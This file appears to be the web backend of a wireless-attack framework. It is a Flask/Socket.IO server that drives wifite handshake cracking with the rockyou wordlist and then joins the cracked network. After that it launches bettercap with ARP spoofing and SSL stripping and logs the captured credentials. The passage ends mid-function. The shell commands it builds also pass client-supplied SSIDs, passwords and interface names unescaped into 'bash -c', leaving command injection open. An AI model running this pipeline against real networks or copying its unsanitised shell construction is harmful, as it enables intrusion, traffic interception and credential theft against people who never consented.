#!/usr/bin/env python3
"""
Vortex Framework — Web Dashboard Backend
Express-like Flask server with Socket.IO for real-time shell control.

Spawns vortex shell scripts as sub-processes and streams output to the browser.
"""

import os
import sys
import json
import signal
import shutil
import subprocess
import threading
import re
import time
import pty
import fcntl
import termios
import struct
import select
import shlex
import errno
from pathlib import Path

# Ensure sbin directories are always in PATH (even when launched as non-root or from venv)
for _sbin in ("/usr/local/sbin", "/usr/sbin", "/sbin"):
    if _sbin not in os.environ.get("PATH", "").split(os.pathsep):
        os.environ["PATH"] = f"{_sbin}{os.pathsep}{os.environ.get('PATH', '')}"

from flask import Flask, render_template, send_from_directory, jsonify, request
from flask_socketio import SocketIO, emit

# Bettercap independent module backend
from bettercap_api import register_bettercap_events, inspect_packet_contents, peek_capture_summary
import report_v2

# ---------------------------------------------------------------------------
# App setup
# ---------------------------------------------------------------------------
BASE_DIR = Path(__file__).resolve().parent.parent  # vortex-framework/
WEB_DIR = Path(__file__).resolve().parent           # vortex-framework/web/
MODULES_DIR = BASE_DIR / "modules"
PLUGINS_DIR = BASE_DIR / "plugins"
WORKSPACE_DIR = BASE_DIR / "workspace"
LOGS_DIR = WORKSPACE_DIR / "logs"
HS_DIR = WORKSPACE_DIR / "handshakes"
CAPTURES_DIR = WORKSPACE_DIR / "captures"
REPORTS_DIR = WORKSPACE_DIR / "reports"

app = Flask(__name__, static_folder="public", template_folder="public")
app.config["SECRET_KEY"] = "vortex-framework-dev"
socketio = SocketIO(app, cors_allowed_origins="*", async_mode="threading")

# ---------------------------------------------------------------------------
# Global state
# ---------------------------------------------------------------------------
state = {
    "stage": 0,          # 0=idle, 1=env_check, 2=wifite, 3=connecting, 4=bettercap
    "interfaces": [],
    "selected_iface": None,
    "monitor_iface": None,
    "networks": [],
    "target_ssid": None,
    "target_pass": None,
    "connected_ip": None,
    "bettercap_strategy": None,
    "process": None,     # active subprocess
    "running": False,
}

STRIP_ANSI = re.compile(r'\x1B\[[0-9;]*[mKHJG]')

def clean(text):
    """Strip ANSI escape codes for web display."""
    return STRIP_ANSI.sub('', text)


def _sudo_prefix():
    """Return 'sudo -n ' when non-root so subprocesses never block on TTY prompts."""
    return "" if os.geteuid() == 0 else "sudo -n "


def _has_root_privileges():
    """Return True if running as root or passwordless sudo is available."""
    if os.geteuid() == 0:
        return True
    try:
        res = subprocess.run(["sudo", "-n", "true"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=2)
        return res.returncode == 0
    except Exception:
        return False


def _detect_all_interfaces():
    """Detect wireless and wired interfaces reliably via iw/ip plus /sys/class/net fallback."""
    wireless_ifaces = set()
    try:
        iw_out = subprocess.check_output(
            "iw dev 2>/dev/null | awk '$1==\"Interface\" {print $2}'",
            shell=True, text=True
        ).strip()
        wireless_ifaces.update(i for i in iw_out.split('\n') if i)
    except Exception:
        pass

    net_names = set()
    try:
        link_out = subprocess.check_output(
            "ip -o link show 2>/dev/null | awk -F': ' '{print $2}'",
            shell=True, text=True
        ).strip()
        for raw_name in link_out.split('\n'):
            name = raw_name.strip().split('@')[0]
            if name and name != "lo":
                net_names.add(name)
    except Exception:
        pass

    sys_net = Path("/sys/class/net")
    if sys_net.exists():
        for entry in sys_net.iterdir():
            if entry.name == "lo":
                continue
            net_names.add(entry.name)
            if (entry / "wireless").exists() or (entry / "phy80211").exists():
                wireless_ifaces.add(entry.name)

    iface_details = []
    for name in sorted(net_names):
        ip_addr = ""
        try:
            ip_addr = subprocess.check_output(
                f"ip -4 addr show dev {name} 2>/dev/null | awk '/inet /{{print $2}}' | head -n 1",
                shell=True, text=True
            ).strip()
        except Exception:
            pass
        iface_type = "wireless" if name in wireless_ifaces else "ethernet"
        iface_details.append({"name": name, "type": iface_type, "ip": ip_addr or None})

    iface_details.sort(key=lambda x: (0 if x["type"] == "wireless" else 1, 0 if x["ip"] else 1, x["name"]))
    return iface_details, len(wireless_ifaces)


def discover_plugins():
    """Discover and parse metadata for all plugins in plugins/."""
    plugins = []
    if not PLUGINS_DIR.exists():
        return plugins

    for path in sorted(PLUGINS_DIR.iterdir()):
        if not path.is_file() or path.suffix not in (".sh", ".py"):
            continue
        text = path.read_text(errors="ignore")[:2048]
        meta = {}
        for key in ("ID", "NAME", "DESC", "STAGE", "VERSION"):
            m = re.search(rf"^#\s*VORTEX_PLUGIN_{key}:\s*(.+)$", text, re.MULTILINE)
            if m:
                meta[key.lower()] = m.group(1).strip()
        plugins.append({
            "id": meta.get("id", path.stem),
            "name": meta.get("name", path.stem),
            "desc": meta.get("desc", "Vortex extension plugin"),
            "stage": meta.get("stage", "standalone"),
            "version": meta.get("version", "1.0.0"),
            "type": path.suffix.lstrip("."),
            "path": str(path),
        })
    return plugins


def list_reports():
    """List generated audit report files in workspace/reports/."""
    if not REPORTS_DIR.exists():
        return []
    reports = []
    for f in sorted(REPORTS_DIR.iterdir(), key=lambda p: p.stat().st_mtime, reverse=True):
        if f.is_file() and f.suffix in (".json", ".html", ".pdf"):
            reports.append({
                "name": f.name,
                "format": f.suffix.lstrip(".").upper(),
                "size": f.stat().st_size,
                "url": f"/api/reports/{f.name}",
            })
    return reports


# ---------------------------------------------------------------------------
# Routes
# ---------------------------------------------------------------------------
@app.route("/")
def index():
    return send_from_directory("public", "index.html")

@app.route("/bettercap")
def bettercap_dashboard():
    """Serve the independent bettercap operations dashboard."""
    return send_from_directory("public", "bettercap.html")

@app.route("/v2")
@app.route("/v2/")
@app.route("/v2/bettercap")
def ui_v2():
    """Serve the minimal futuristic Vortex UI v2 workspace."""
    return send_from_directory("public/v2", "index.html")

@app.route("/v2/<path:path>")
def ui_v2_assets(path):
    """Serve static assets for Vortex UI v2."""
    return send_from_directory("public/v2", path)

def _safe_send_from_dir(base_dir: Path, filename: str, allowed_suffixes=None):
    """Strictly validate relative paths inside base_dir before serving."""
    if not filename or "\x00" in filename or "\\" in filename:
        return jsonify({"error": "Invalid path"}), 400
    norm_parts = Path(filename).parts
    if any(part in ("", "..") for part in norm_parts) or Path(filename).is_absolute():
        return jsonify({"error": "Path traversal denied"}), 403
    root = base_dir.resolve()
    target = (root / filename).resolve()
    try:
        target.relative_to(root)
    except ValueError:
        return jsonify({"error": "Path traversal denied"}), 403
    if allowed_suffixes is not None and target.suffix.lower() not in allowed_suffixes:
        return jsonify({"error": "File type not permitted"}), 403
    if not target.is_file():
        return jsonify({"error": "Not found"}), 404
    return send_from_directory(str(root), str(target.relative_to(root)))

@app.route("/betaUI")
@app.route("/betaUI/")
@app.route("/beta")
@app.route("/beta/")
def ui_beta():
    """Serve the next-gen Vortex Studio Beta UI (spatial glass, 8 env-adaptive themes, motion engine)."""
    return send_from_directory("public/betaUI", "index.html")

@app.route("/betaUI/<path:path>")
def ui_beta_assets(path):
    """Serve static assets for Vortex Studio Beta UI safely."""
    return _safe_send_from_dir(BASE_DIR / "web" / "public" / "betaUI", path)

@app.route("/docs-assets/<path:filename>")
def docs_screenshot_assets(filename):
    """Serve project screenshots safely for the /betaUI presentation showcase."""
    return _safe_send_from_dir(
        BASE_DIR / "documentation" / "screenshots",
        filename,
        allowed_suffixes={".png", ".jpg", ".jpeg", ".webp", ".svg"},
    )

@app.route("/docs-videos/<path:filename>")
def docs_video_assets(filename):
    """Serve presentation walkthrough videos safely from documentation/videos/."""
    return _safe_send_from_dir(
        BASE_DIR / "documentation" / "videos",
        filename,
        allowed_suffixes={".mp4", ".webm"},
    )

@app.route("/docs-handouts/<path:filename>")
def docs_handout_assets(filename):
    """Serve standalone offline keynote deck/handout artifacts safely from documentation/."""
    allowed = {"Vortex_Framework_Keynote_Handout.pdf", "Vortex_Framework_Keynote_Deck.html"}
    if filename not in allowed:
        return jsonify({"error": "Resource not available"}), 403
    return _safe_send_from_dir(
        BASE_DIR / "documentation",
        filename,
        allowed_suffixes={".pdf", ".html"},
    )

@app.route("/css/<path:path>")
def css(path):
    return send_from_directory("public/css", path)

@app.route("/js/<path:path>")
def js(path):
    return send_from_directory("public/js", path)

@app.route("/api/state")
def get_state():
    """Return current framework state (sans subprocess handle)."""
    safe = {k: v for k, v in state.items() if k != "process"}
    return jsonify(safe)


@app.route("/api/health")
def api_health():
    """Healthcheck endpoint for service scripts and monitoring."""
    return jsonify({
        "status": "ok",
        "port": 1337,
        "stage": state["stage"],
        "running": state["running"],
        "is_root": os.geteuid() == 0,
    })


@app.route("/api/plugins")
def api_plugins():
    """Return metadata for all registered extension plugins."""
    return jsonify({"plugins": discover_plugins()})


@app.route("/api/reports")
def api_reports():
    """Return generated executive audit reports."""
    return jsonify({"reports": list_reports()})


@app.route("/api/reports/<path:filename>")
def api_download_report(filename):
    """Serve a generated report file safely from workspace/reports/."""
    return send_from_directory(str(REPORTS_DIR), filename)


@app.route("/api/v2/workspace")
def api_v2_workspace():
    """Read-only workspace inventory for UI v2 (captures, credentials log, plugins, reports)."""
    captures = []
    seen_paths = set()
    for label, directory in (("captures", CAPTURES_DIR), ("handshakes", HS_DIR), ("logs", LOGS_DIR)):
        if not directory.exists():
            continue
        for ext in ("*.cap", "*.pcap", "*.pcapng"):
            for f in directory.glob(ext):
                resolved = str(f)
                if resolved in seen_paths or not f.is_file():
                    continue
                seen_paths.add(resolved)
                st = f.stat()
                captures.append({
                    "name": f.name,
                    "path": resolved,
                    "source": label,
                    "size": st.st_size,
                    "mtime": st.st_mtime,
                    "modified": time.strftime("%Y-%m-%d %H:%M", time.localtime(st.st_mtime)),
                })
    captures.sort(key=lambda item: item["mtime"], reverse=True)
    for item in captures:
        item.pop("mtime", None)

    cred_lines = []
    creds_file = LOGS_DIR / "captured_credentials.txt"
    if creds_file.exists():
        raw_lines = [ln.strip() for ln in creds_file.read_text(errors="ignore").splitlines() if ln.strip()]
        cred_lines = list(reversed(raw_lines[-50:]))

    return jsonify({
        "captures": captures,
        "credentials_log": cred_lines,
        "plugins": discover_plugins(),
        "reports": list_reports(),
    })


_v2_report_cache = {"data": None}


def _list_v2_report_files():
    if not REPORTS_DIR.exists():
        return []
    files = []
    for f in sorted(REPORTS_DIR.iterdir(), key=lambda p: p.stat().st_mtime, reverse=True):
        if not f.is_file() or f.name == report_v2.META_FILENAME:
            continue
        if f.suffix.lower() not in (".html", ".pdf", ".json", ".md", ".csv"):
            continue
        st = f.stat()
        files.append({
            "name": f.name,
            "format": f.suffix.lstrip(".").upper(),
            "size": st.st_size,
            "modified": time.strftime("%Y-%m-%d %H:%M", time.localtime(st.st_mtime)),
            "url": f"/api/reports/{f.name}",
            "is_executive": f.name.startswith("vortex_exec_"),
        })
    return files


@app.route("/api/v2/reports/bundle")
def api_v2_reports_bundle():
    """List all generated v2 executive and legacy audit report files."""
    return jsonify({"reports": _list_v2_report_files()})


@app.route("/api/v2/reports/latest")
def api_v2_reports_latest():
    """Return latest comprehensive assessment report (cached or freshly computed)."""
    force_refresh = request.args.get("refresh") == "1"
    if _v2_report_cache["data"] is None or force_refresh:
        _v2_report_cache["data"] = report_v2.build_comprehensive_report(
            WORKSPACE_DIR, LOGS_DIR, REPORTS_DIR
        )
    else:
        # Always merge freshest persisted metadata/statuses
        meta_state = report_v2.load_v2_report_state(REPORTS_DIR)
        cached = _v2_report_cache["data"]
        cached["metadata"] = meta_state["metadata"]
        for f in cached.get("findings", []):
            f["status"] = meta_state["finding_statuses"].get(f["id"], f.get("status", "open"))
            f["analyst_note"] = meta_state["finding_notes"].get(f["id"], f.get("analyst_note", ""))
        cached["posture"] = report_v2.compute_posture(cached.get("findings", []))

    return jsonify({
        "report": _v2_report_cache["data"],
        "files": _list_v2_report_files(),
    })


@app.route("/api/v2/reports/generate", methods=["POST"])
def api_v2_reports_generate():
    """Generate and export an extensive HTML + JSON + MD + CSV + PDF audit package."""
    payload = request.get_json(silent=True) or {}
    include_pdf = bool(payload.get("include_pdf", True))
    report = report_v2.build_comprehensive_report(
        WORKSPACE_DIR, LOGS_DIR, REPORTS_DIR, metadata_override=payload
    )
    export_res = report_v2.export_report_bundle(report, REPORTS_DIR, render_pdf=include_pdf)
    _v2_report_cache["data"] = report
    return jsonify({
        "report": report,
        "export": export_res,
        "files": _list_v2_report_files(),
    })


@app.route("/api/v2/reports/finding-status", methods=["POST"])
def api_v2_reports_finding_status():
    """Persist remediation status and analyst note for a finding ID."""
    payload = request.get_json(silent=True) or {}
    finding_id = str(payload.get("id", "")).strip()
    status = str(payload.get("status", "")).strip()
    note = payload.get("note")

    allowed_statuses = {"open", "in_progress", "fixed", "accepted"}
    if not finding_id or status not in allowed_statuses:
        return jsonify({"error": "Invalid finding id or status"}), 400

    meta_state = report_v2.load_v2_report_state(REPORTS_DIR)
    meta_state["finding_statuses"][finding_id] = status
    if note is not None:
        meta_state["finding_notes"][finding_id] = str(note)[:1500]
    report_v2.save_v2_report_state(REPORTS_DIR, meta_state)

    if _v2_report_cache["data"] is None:
        _v2_report_cache["data"] = report_v2.build_comprehensive_report(
            WORKSPACE_DIR, LOGS_DIR, REPORTS_DIR
        )
    cached = _v2_report_cache["data"]
    for f in cached.get("findings", []):
        if f["id"] == finding_id:
            f["status"] = status
            if note is not None:
                f["analyst_note"] = str(note)[:1500]
    cached["posture"] = report_v2.compute_posture(cached.get("findings", []))

    return jsonify({
        "id": finding_id,
        "status": status,
        "posture": cached["posture"],
        "findings": cached["findings"],
    })


@app.route("/api/v2/reports/flag-credential", methods=["POST"])
def api_v2_reports_flag_credential():
    """Manually flag an inspected packet/cleartext credential flow into the audit report logs."""
    payload = request.get_json(silent=True) or {}
    if not payload.get("src") and not payload.get("info"):
        return jsonify({"error": "Packet details required"}), 400
    record = report_v2.record_flagged_credential(LOGS_DIR, payload)
    _v2_report_cache["data"] = report_v2.build_comprehensive_report(
        WORKSPACE_DIR, LOGS_DIR, REPORTS_DIR
    )
    return jsonify({
        "status": "flagged",
        "record": {
            "time": record["time"],
            "frame_num": record["frame_num"],
            "src": record["src"],
            "dst": record["dst"],
            "exposed_fields": [
                {"name": f["name"], "location": f["location"], "masked": f["masked"]}
                for f in record["exposed_fields"]
            ],
        },
        "report": _v2_report_cache["data"],
    })


@app.route("/api/v2/packets/inspect")
def api_v2_packets_inspect():
    """Deep-inspect a single packet frame (PDML dissection tree, hex dump, printable strings)."""
    raw_frame = request.args.get("frame", "").strip()
    source = request.args.get("source", "").strip()
    if not raw_frame.isdigit() or int(raw_frame) <= 0:
        return jsonify({"error": "Valid positive integer frame number required"}), 400
    payload, status = inspect_packet_contents(int(raw_frame), source_path=source)
    return jsonify(payload), status


@app.route("/api/v2/captures/peek")
def api_v2_captures_peek():
    """Return quick summary metadata (protocols, SSIDs, duration) for a workspace capture file."""
    source = request.args.get("source", "").strip()
    if not source:
        return jsonify({"error": "source parameter required"}), 400
    payload, status = peek_capture_summary(source)
    return jsonify(payload), status


# ---------------------------------------------------------------------------
# Socket.IO — Real-time command bridge
# ---------------------------------------------------------------------------

def stream_output(proc, stage_name):
    """Read a subprocess stdout line-by-line and emit to all clients."""
    try:
        for line in iter(proc.stdout.readline, ''):
            if not line:
                break
            socketio.emit("terminal_output", {
                "stage": stage_name,
                "line": line.rstrip('\n'),
                "clean": clean(line.rstrip('\n')),
            })
        proc.wait()
        socketio.emit("stage_complete", {
            "stage": stage_name,
            "exit_code": proc.returncode,
        })
    except Exception as e:
        socketio.emit("terminal_output", {
            "stage": stage_name,
            "line": f"[error] {e}",
            "clean": f"[error] {e}",
        })


def run_shell(cmd, stage_name, cwd=None):
    """Spawn a shell command, stream output, track in state."""
    if state["process"] and state["process"].poll() is None:
        state["process"].terminate()
        time.sleep(0.5)

    socketio.emit("terminal_output", {
        "stage": stage_name,
        "line": f"$ {cmd}",
        "clean": f"$ {cmd}",
    })

    proc = subprocess.Popen(
        cmd, shell=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        stdin=subprocess.PIPE,
        text=True,
        cwd=cwd or str(BASE_DIR),
        bufsize=1,
    )
    state["process"] = proc

    t = threading.Thread(target=stream_output, args=(proc, stage_name), daemon=True)
    t.start()
    return proc


@socketio.on("connect")
def on_connect():
    safe = {k: v for k, v in state.items() if k != "process"}
    emit("state_update", safe)
    emit("terminal_output", {
        "stage": "system",
        "line": "[+] Connected to Vortex Dashboard",
        "clean": "[+] Connected to Vortex Dashboard",
    })


# --- Stage 1: Environment Check ---
@socketio.on("run_env_check")
def run_env_check():
    state["stage"] = 1
    state["running"] = True
    socketio.emit("stage_start", {"stage": "env_check"})

    # Check dependencies
    tools = ["wifite", "bettercap", "nmcli", "iw", "airmon-ng", "tshark", "aircrack-ng", "python3"]
    results = {}
    for tool in tools:
        found = bool(shutil.which(tool))
        results[tool] = found
        status = "✓" if found else "✗ MISSING"
        socketio.emit("terminal_output", {
            "stage": "env_check",
            "line": f"  [{status}] {tool}",
            "clean": f"  [{status}] {tool}",
        })

    socketio.emit("dep_check_result", results)

    # Detect wireless + wired interfaces
    iface_details, wireless_count = _detect_all_interfaces()
    ordered_names = [i["name"] for i in iface_details]

    state["interfaces"] = ordered_names
    socketio.emit("interfaces_found", {
        "interfaces": ordered_names,
        "details": iface_details,
        "wireless_count": wireless_count,
        "is_root": os.geteuid() == 0,
        "has_privileges": _has_root_privileges(),
    })

    if not _has_root_privileges():
        socketio.emit("terminal_output", {
            "stage": "env_check",
            "line": "  [!] Running without root privileges. Start via './vortex_web.sh start' or 'sudo ./vortex.sh web' for one-time root grant.",
            "clean": "  [!] Running without root privileges. Start via './vortex_web.sh start' or 'sudo ./vortex.sh web' for one-time root grant.",
        })

    if iface_details:
        summary = ", ".join(f"{i['name']} ({i['type']}{', ' + i['ip'] if i['ip'] else ''})" for i in iface_details)
        socketio.emit("terminal_output", {
            "stage": "env_check",
            "line": f"  [+] Network interfaces: {summary}",
            "clean": f"  [+] Network interfaces: {summary}",
        })
    else:
        socketio.emit("terminal_output", {
            "stage": "env_check",
            "line": "  [-] No network interfaces detected",
            "clean": "  [-] No network interfaces detected",
        })

    state["running"] = False
    socketio.emit("stage_complete", {"stage": "env_check", "exit_code": 0})


# --- Stage 2: Interface selection + Wifite ---
@socketio.on("select_interface")
def select_interface(data):
    state["selected_iface"] = data.get("iface", "")
    socketio.emit("terminal_output", {
        "stage": "system",
        "line": f"  [+] Interface selected: {state['selected_iface']}",
        "clean": f"  [+] Interface selected: {state['selected_iface']}",
    })
    socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})


@socketio.on("scan_networks")
def scan_networks():
    """Use nmcli to scan and return network list for the UI table."""
    iface = state.get("selected_iface", "")
    if not iface:
        socketio.emit("terminal_output", {
            "stage": "scan",
            "line": "[-] No interface selected",
            "clean": "[-] No interface selected",
        })
        return

    socketio.emit("stage_start", {"stage": "scan"})
    socketio.emit("terminal_output", {
        "stage": "scan",
        "line": f"[*] Scanning networks on {iface}...",
        "clean": f"[*] Scanning networks on {iface}...",
    })

    try:
        subprocess.run(
            f"nmcli dev wifi rescan ifname {iface}",
            shell=True, capture_output=True, timeout=10
        )
        time.sleep(2)
        result = subprocess.run(
            f"nmcli -t -f SSID,BSSID,CHAN,SIGNAL,SECURITY dev wifi list ifname {iface}",
            shell=True, capture_output=True, text=True, timeout=10
        )
        lines = result.stdout.strip().split('\n')
        networks = []
        for line in lines:
            if not line:
                continue
            # nmcli -t format has colons — BSSID contains colons so parse carefully
            # Find the MAC address first
            mac_match = re.search(r'([0-9A-Fa-f]{2}\\?:){5}[0-9A-Fa-f]{2}', line)
            if not mac_match:
                # Try simpler split
                parts = line.split(':')
                if len(parts) >= 5:
                    networks.append({
                        "ssid": parts[0] or "<hidden>",
                        "bssid": ':'.join(parts[1:7]),
                        "channel": parts[7] if len(parts) > 7 else "?",
                        "signal": parts[8] if len(parts) > 8 else "?",
                        "security": ':'.join(parts[9:]) if len(parts) > 9 else "OPN",
                    })
            else:
                raw_bssid = mac_match.group(0)
                bssid = raw_bssid.replace('\\', '')
                idx = line.index(raw_bssid)
                # Unescape any colons in the SSID
                ssid = line[:idx].rstrip(':').replace('\\:', ':') or "<hidden>"
                rest = line[idx + len(raw_bssid):].lstrip(':')
                rest_parts = rest.split(':')
                networks.append({
                    "ssid": ssid,
                    "bssid": bssid,
                    "channel": rest_parts[0] if len(rest_parts) > 0 else "?",
                    "signal": rest_parts[1] if len(rest_parts) > 1 else "?",
                    "security": ':'.join(rest_parts[2:]) if len(rest_parts) > 2 else "OPN",
                })

        state["networks"] = networks
        socketio.emit("networks_found", {"networks": networks})
        socketio.emit("terminal_output", {
            "stage": "scan",
            "line": f"[+] Found {len(networks)} network(s)",
            "clean": f"[+] Found {len(networks)} network(s)",
        })
    except Exception as e:
        socketio.emit("terminal_output", {
            "stage": "scan",
            "line": f"[-] Scan error: {e}",
            "clean": f"[-] Scan error: {e}",
        })


@socketio.on("run_wifite")
def run_wifite():
    """Launch full wifite attack via the shell module."""
    iface = state.get("selected_iface", "")
    if not iface:
        socketio.emit("terminal_output", {
            "stage": "wifite",
            "line": "[-] No interface selected. Lock an interface in Stage 1 first.",
            "clean": "[-] No interface selected. Lock an interface in Stage 1 first.",
        })
        socketio.emit("stage_complete", {"stage": "wifite", "exit_code": 1})
        return

    if not shutil.which("wifite"):
        socketio.emit("terminal_output", {
            "stage": "wifite",
            "line": "[-] wifite binary not found in PATH (/usr/sbin).",
            "clean": "[-] wifite binary not found in PATH (/usr/sbin).",
        })
        socketio.emit("stage_complete", {"stage": "wifite", "exit_code": 1})
        return

    if not _has_root_privileges():
        socketio.emit("terminal_output", {
            "stage": "wifite",
            "line": "[-] Root privileges required to run Wifite. Restart server via './vortex_web.sh start' or 'sudo ./vortex.sh web'.",
            "clean": "[-] Root privileges required to run Wifite. Restart server via './vortex_web.sh start' or 'sudo ./vortex.sh web'.",
        })
        socketio.emit("stage_complete", {"stage": "wifite", "exit_code": 1})
        return

    state["stage"] = 2
    state["running"] = True
    socketio.emit("stage_start", {"stage": "wifite"})

    os.makedirs(str(HS_DIR), exist_ok=True)
    os.makedirs(str(LOGS_DIR), exist_ok=True)

    wordlist = ""
    for candidate in ("/usr/share/wordlists/rockyou.txt", "/tmp/rockyou.txt", "/usr/share/wordlists/fasttrack.txt"):
        if os.path.exists(candidate):
            wordlist = candidate
            break
    dict_flag = f"--dict {wordlist}" if wordlist else ""
    sudo_pfx = _sudo_prefix()

    wifite_inner = f"wifite -i $MON_IF --hs-dir {HS_DIR} {dict_flag} --kill"
    if shutil.which("script"):
        wifite_exec = f"script -qefc '{wifite_inner}' /dev/null 2>&1"
    else:
        wifite_exec = f"{wifite_inner} 2>&1"

    # Build the command using our shell module's logic inline
    cmd = f"""
        {sudo_pfx}bash -c '
            export PATH="/usr/local/sbin:/usr/sbin:/sbin:$PATH"
            export ORIGINAL_IFACE="{iface}"
            airmon-ng check kill 2>/dev/null
            systemctl stop NetworkManager 2>/dev/null
            sleep 1
            airmon-ng start {iface} 2>&1
            MON_IF=$(iw dev 2>/dev/null | awk "\\$1==\\"Interface\\" && \\$2~/mon/{{print \\$2}}" | head -1)
            if [ -z "$MON_IF" ]; then MON_IF="{iface}mon"; fi
            echo "MONITOR_IFACE=$MON_IF"
            cd {WORKSPACE_DIR}
            {wifite_exec}
            EXIT_CODE=$?
            echo "WIFITE_EXIT_CODE=$EXIT_CODE"
            airmon-ng stop $MON_IF 2>/dev/null || true
            airmon-ng stop {iface} 2>/dev/null || true
            ip link set {iface} down 2>/dev/null || true
            iw dev {iface} set type managed 2>/dev/null || true
            ip link set {iface} up 2>/dev/null || true
            systemctl restart NetworkManager 2>/dev/null || true
            echo "INTERFACE_RESTORED={iface}"
        '
    """
    proc = run_shell(cmd.strip(), "wifite")

    def monitor_wifite():
        proc.wait()
        state["running"] = False
        # Check cracked.txt
        cracked_file = WORKSPACE_DIR / "cracked.txt"
        if cracked_file.exists():
            content = cracked_file.read_text().strip()
            lines = content.split('\n')
            if len(lines) > 1:
                last = lines[-1].split(',')
                if len(last) >= 5 and last[4]:
                    state["target_ssid"] = last[2].strip()
                    state["target_pass"] = last[4].strip()
                    socketio.emit("credentials_found", {
                        "ssid": state["target_ssid"],
                        "password": state["target_pass"],
                    })
        # Fallback: check cracked.json (newer wifite2)
        cracked_json = WORKSPACE_DIR / "cracked.json"
        if not state["target_pass"] and cracked_json.exists():
            try:
                entries = json.loads(cracked_json.read_text(errors="ignore"))
                if isinstance(entries, list) and entries:
                    last_e = entries[-1]
                    ssid_v = (last_e.get("essid") or "").strip()
                    psk_v = (last_e.get("psk") or last_e.get("key") or "").strip()
                    if ssid_v and psk_v:
                        state["target_ssid"] = ssid_v
                        state["target_pass"] = psk_v
                        socketio.emit("credentials_found", {"ssid": ssid_v, "password": psk_v})
            except Exception:
                pass
        socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})

    threading.Thread(target=monitor_wifite, daemon=True).start()


# --- Stage 3: Connect to network ---
@socketio.on("set_credentials")
def set_credentials(data):
    state["target_ssid"] = data.get("ssid", "")
    state["target_pass"] = data.get("password", "")
    socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})


@socketio.on("connect_network")
def connect_network():
    iface = state.get("selected_iface", "")
    ssid = state.get("target_ssid", "")
    psk = state.get("target_pass", "")

    if not all([iface, ssid, psk]):
        socketio.emit("terminal_output", {
            "stage": "connect",
            "line": "[-] Missing interface, SSID, or password",
            "clean": "[-] Missing interface, SSID, or password",
        })
        return

    state["stage"] = 3
    state["running"] = True
    socketio.emit("stage_start", {"stage": "connect"})

    sudo_pfx = _sudo_prefix()
    cmd = f"""{sudo_pfx}bash -c '
        nmcli dev wifi rescan ifname {iface} 2>/dev/null
        sleep 2
        nmcli dev wifi connect "{ssid}" password "{psk}" ifname {iface} 2>&1
        if [ $? -eq 0 ]; then
            sleep 3
            IP=$(ip -4 addr show dev {iface} 2>/dev/null | awk "/inet /{{print \\$2}}" | cut -d/ -f1 | head -1)
            echo "ASSIGNED_IP=$IP"
            echo "CONNECTION_SUCCESS"
        else
            echo "CONNECTION_FAILED"
        fi
    '"""

    proc = run_shell(cmd.strip(), "connect")

    def monitor_connect():
        proc.wait()
        state["running"] = False
        # Try to grab IP
        try:
            ip_out = subprocess.check_output(
                f"ip -4 addr show dev {iface} 2>/dev/null | awk '/inet /{{print $2}}' | cut -d/ -f1 | head -1",
                shell=True, text=True
            ).strip()
            if ip_out:
                state["connected_ip"] = ip_out
                socketio.emit("connection_established", {"ip": ip_out, "ssid": ssid})
        except Exception:
            pass
        socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})

    threading.Thread(target=monitor_connect, daemon=True).start()


# --- Stage 4: Bettercap ---
@socketio.on("run_bettercap")
def run_bettercap(data):
    strategy = data.get("strategy", 1)
    iface = state.get("selected_iface", "")
    if not iface:
        socketio.emit("terminal_output", {
            "stage": "bettercap",
            "line": "[-] No interface selected. Select an interface in Stage 1 first.",
            "clean": "[-] No interface selected. Select an interface in Stage 1 first.",
        })
        socketio.emit("stage_complete", {"stage": "bettercap", "exit_code": 1})
        return

    if not shutil.which("bettercap"):
        socketio.emit("terminal_output", {
            "stage": "bettercap",
            "line": "[-] bettercap binary not found.",
            "clean": "[-] bettercap binary not found.",
        })
        socketio.emit("stage_complete", {"stage": "bettercap", "exit_code": 1})
        return

    if not _has_root_privileges():
        socketio.emit("terminal_output", {
            "stage": "bettercap",
            "line": "[-] Root privileges required to run Bettercap. Restart server via './vortex_web.sh start' or 'sudo ./vortex.sh web'.",
            "clean": "[-] Root privileges required to run Bettercap. Restart server via './vortex_web.sh start' or 'sudo ./vortex.sh web'.",
        })
        socketio.emit("stage_complete", {"stage": "bettercap", "exit_code": 1})
        return

    state["stage"] = 4
    state["running"] = True
    state["bettercap_strategy"] = strategy
    socketio.emit("stage_start", {"stage": "bettercap"})

    os.makedirs(str(LOGS_DIR), exist_ok=True)

    caplet_lines = [
        "events.ignore net.probe",
        "events.ignore endpoint.lost",
        "net.probe on",
        f"set net.sniff.output {LOGS_DIR}/vortex_capture.pcap",
        "set net.sniff.verbose false",
        "net.sniff on",
        "set net.sniff.regexp .*",
    ]
    if strategy == 2:
        caplet_lines += [
            "set arp.spoof.fullduplex true",
            "set arp.spoof.internal true",
            "arp.spoof on",
            "set http.proxy.sslstrip true",
            "http.proxy on",
        ]

    caplet_path = "/tmp/vortex_runtime.cap"
    with open(caplet_path, 'w') as f:
        f.write('\n'.join(caplet_lines) + '\n')

    sudo_pfx = _sudo_prefix()
    ip_fwd_cmd = f"{sudo_pfx}sysctl -w net.ipv4.ip_forward=1 >/dev/null 2>&1; " if strategy == 2 else ""
    cmd = f"{ip_fwd_cmd}{sudo_pfx}bettercap -no-colors -no-history -iface {iface} -caplet {caplet_path} 2>&1"
    run_shell(cmd, "bettercap")


# --- Extension Plugins & Audit Reports ---
@socketio.on("list_plugins")
def handle_list_plugins():
    emit("plugins_list", {"plugins": discover_plugins(), "reports": list_reports()})


@socketio.on("run_plugin")
def handle_run_plugin(data):
    plugin_id = data.get("plugin_id", "")
    iface = data.get("iface") or state.get("selected_iface") or ""
    plugins = {p["id"]: p for p in discover_plugins()}
    plugin = plugins.get(plugin_id)
    if not plugin:
        emit("terminal_output", {
            "stage": "plugin",
            "line": f"[-] Plugin not found: {plugin_id}",
            "clean": f"[-] Plugin not found: {plugin_id}",
        })
        return

    os.makedirs(str(LOGS_DIR), exist_ok=True)
    os.makedirs(str(REPORTS_DIR), exist_ok=True)

    runner = sys.executable if plugin["type"] == "py" else "bash"
    iface_flag = f"--iface {iface}" if iface else ""
    cmd = f"{runner} '{plugin['path']}' {iface_flag} --workspace '{WORKSPACE_DIR}' --log-dir '{LOGS_DIR}' 2>&1"
    proc = run_shell(cmd.strip(), "plugin")

    def monitor_plugin():
        proc.wait()
        socketio.emit("plugin_complete", {
            "plugin_id": plugin_id,
